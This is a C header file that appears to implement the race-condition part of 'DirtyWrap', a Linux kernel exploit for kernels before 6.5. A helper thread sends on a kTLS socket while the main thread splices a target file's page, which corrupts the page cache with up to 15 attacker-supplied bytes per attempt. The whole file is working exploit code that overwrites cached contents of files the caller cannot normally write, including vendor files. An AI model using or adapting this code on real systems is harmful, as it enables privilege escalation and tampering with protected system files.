/*
 * DirtyWrap race helper for kernels without splice_to_socket() (pre-6.5).
 *
 * The deterministic single-thread sequence only works on kernels with
 * splice_to_socket(). On older kernels a splice hands over one page at a time
 * and closes the TLS record on the last page. A helper thread sends on the
 * same kTLS socket while the main thread splices a multi-segment pipe, so the
 * second send can coalesce with the open record and wrap the copy cursor onto
 * the spliced file page.
 *
 * This is a C port of the race route from DirtyWrap.py by Juan Agustin
 * Niccolini (MIT). The caller owns the transport/pipe and supplies a chunk of
 * at most 15 bytes; the caller must verify the target page cache afterwards.
 */
#ifndef DW_RACE_H
#define DW_RACE_H

#include <errno.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

#ifndef SYS_splice
#define SYS_splice __NR_splice
#endif
#ifndef SYS_vmsplice
#define SYS_vmsplice __NR_vmsplice
#endif

#define DW_RACE_DEFAULT_DELAY 5

struct dw_race_state {
    int tls_fd;
    int send_len;
    int error;
    int stop;
    int step;
    int delay_iters;
    unsigned char payload[16]; /* leading 0x90 gadget + up to 15 payload bytes */
};

struct dw_race_session {
    pthread_t thread;
    struct dw_race_state st;
    int started;
};

static inline void dw_race_cpu_relax(void)
{
#if defined(__aarch64__) || defined(__arm__)
    __asm__ __volatile__("yield" ::: "memory");
#else
    sched_yield();
#endif
}

static void *dw_race_sender(void *arg)
{
    struct dw_race_state *st = (struct dw_race_state *)arg;

    for (;;) {
        int step;
        if (__atomic_load_n(&st->stop, __ATOMIC_ACQUIRE))
            break;
        step = __atomic_load_n(&st->step, __ATOMIC_ACQUIRE);
        if (step == 1) {
            ssize_t n = send(st->tls_fd, st->payload, 1, MSG_MORE);
            if (n != 1)
                __atomic_store_n(&st->error, 1, __ATOMIC_RELEASE);
            __atomic_store_n(&st->step, 2, __ATOMIC_RELEASE);
        } else if (step == 3) {
            for (int i = 0; i < st->delay_iters; i++)
                dw_race_cpu_relax();
            ssize_t n = send(st->tls_fd, st->payload, st->send_len, MSG_MORE);
            if (n != (ssize_t)st->send_len)
                __atomic_store_n(&st->error, 1, __ATOMIC_RELEASE);
            __atomic_store_n(&st->step, 4, __ATOMIC_RELEASE);
        } else if (step == 0) {
            sched_yield();
        } else {
            dw_race_cpu_relax();
        }
    }
    return NULL;
}

static inline int dw_race_wait_step(struct dw_race_state *st, int want)
{
    unsigned int spins = 0;
    while (__atomic_load_n(&st->step, __ATOMIC_ACQUIRE) != want) {
        if (__atomic_load_n(&st->error, __ATOMIC_ACQUIRE))
            return -1;
        if ((++spins & 0xfffU) == 0)
            sched_yield();
        dw_race_cpu_relax();
    }
    return 0;
}

typedef int (*dw_race_fill_pipe_fn)(void *ctx, off_t off, size_t n, int pipe_w);

static int dw_race_splice_file_fill(void *ctx, off_t off, size_t n, int pipe_w)
{
    int target_fd = *(int *)ctx;
    off_t chunk_off = off;
    return syscall(SYS_splice, target_fd, &chunk_off, pipe_w, NULL, n, 0) ==
           (ssize_t)n ? 0 : -1;
}

static int dw_race_session_start(struct dw_race_session *s, int tls_fd)
{
    memset(s, 0, sizeof(*s));
    s->st.tls_fd = tls_fd;
    if (pthread_create(&s->thread, NULL, dw_race_sender, &s->st) != 0)
        return -1;
    s->started = 1;
    return 0;
}

static void dw_race_session_stop(struct dw_race_session *s)
{
    if (!s->started)
        return;
    __atomic_store_n(&s->st.stop, 1, __ATOMIC_RELEASE);
    pthread_join(s->thread, NULL);
    s->started = 0;
}

/*
 * One race attempt for n <= 15 bytes at off on a live session/transport.
 * tls_fd is a loopback kTLS socket with TLS_TX installed; sp[0]/sp[1] are an
 * AF_UNIX SOCK_STREAM socketpair; p[0]/p[1] are an empty pipe. fill_pipe must
 * put n bytes of the target file into pipe_w (direct splice, or the
 * crash_dump64 bridge for vendor files). Returns 0 if the syscalls completed,
 * -1 otherwise. Success of the page-cache write must be checked by the caller.
 * On failure the session is stopped and must be restarted by the caller.
 */
static int dw_race_session_attempt(struct dw_race_session *s,
                                   int sp0, int sp1, int p0, int p1,
                                   off_t off, const unsigned char *payload,
                                   size_t n, dw_race_fill_pipe_fn fill_pipe,
                                   void *ctx, int delay_iters)
{
    struct dw_race_state *st = &s->st;
    struct iovec iov;
    unsigned char filler_buf[16];
    unsigned char gadget[4096];
    size_t filler;
    int ret = -1;

    if (!s->started || n == 0 || n > 15)
        return -1;

    st->send_len = (int)n + 1;
    st->payload[0] = 0x90;
    memcpy(st->payload + 1, payload, n);
    st->delay_iters = delay_iters;
    __atomic_store_n(&st->error, 0, __ATOMIC_RELEASE);

    filler = 16 - n;
    memset(filler_buf, 'C', filler);
    memset(gadget, 0, sizeof(gadget));
    iov.iov_base = gadget;
    iov.iov_len = 1;

    __atomic_store_n(&st->step, 1, __ATOMIC_RELEASE);
    if (dw_race_wait_step(st, 2) != 0)
        goto fail;

    if (send(sp0, filler_buf, filler, 0) != (ssize_t)filler)
        goto fail;
    if (fill_pipe(ctx, off, n, p1) != 0)
        goto fail;
    if (syscall(SYS_splice, sp1, NULL, p1, NULL, filler, 0) != (ssize_t)filler)
        goto fail;
    if (syscall(SYS_vmsplice, p1, &iov, 1, 0) != 1)
        goto fail;

    __atomic_store_n(&st->step, 3, __ATOMIC_RELEASE);
    if (syscall(SYS_splice, p0, NULL, st->tls_fd, NULL, n + filler + 1, 0) !=
        (ssize_t)(n + filler + 1))
        goto fail;
    if (dw_race_wait_step(st, 4) != 0)
        goto fail;
    if (__atomic_load_n(&st->error, __ATOMIC_ACQUIRE))
        goto fail;

    ret = 0;
    __atomic_store_n(&st->step, 0, __ATOMIC_RELEASE);
    {
        unsigned char drain[4096];
        (void)send(st->tls_fd, "Z", 1, 0);
        while (recv(st->tls_fd, drain, sizeof(drain), MSG_DONTWAIT) > 0) { }
    }
    return ret;

fail:
    dw_race_session_stop(s);
    return -1;
}

static int dw_race_write_chunk_fill_ex(int tls_fd, int sp0, int sp1,
                                       int p0, int p1, off_t off,
                                       const unsigned char *payload, size_t n,
                                       dw_race_fill_pipe_fn fill_pipe, void *ctx,
                                       int delay_iters)
{
    struct dw_race_session s;
    int ret = -1;
    if (dw_race_session_start(&s, tls_fd) != 0)
        return -1;
    ret = dw_race_session_attempt(&s, sp0, sp1, p0, p1, off, payload, n,
                                  fill_pipe, ctx, delay_iters);
    dw_race_session_stop(&s);
    return ret;
}

static int dw_race_write_chunk_fill(int tls_fd, int sp0, int sp1,
                                    int p0, int p1, off_t off,
                                    const unsigned char *payload, size_t n,
                                    dw_race_fill_pipe_fn fill_pipe, void *ctx)
{
    return dw_race_write_chunk_fill_ex(tls_fd, sp0, sp1, p0, p1, off, payload, n,
                                       fill_pipe, ctx, DW_RACE_DEFAULT_DELAY);
}

static inline int dw_race_write_chunk(int target_fd, int tls_fd,
                                      int sp0, int sp1, int p0, int p1,
                                      off_t off, const unsigned char *payload,
                                      size_t n)
{
    return dw_race_write_chunk_fill(tls_fd, sp0, sp1, p0, p1, off, payload, n,
                                    dw_race_splice_file_fill, &target_fd);
}

#endif /* DW_RACE_H */
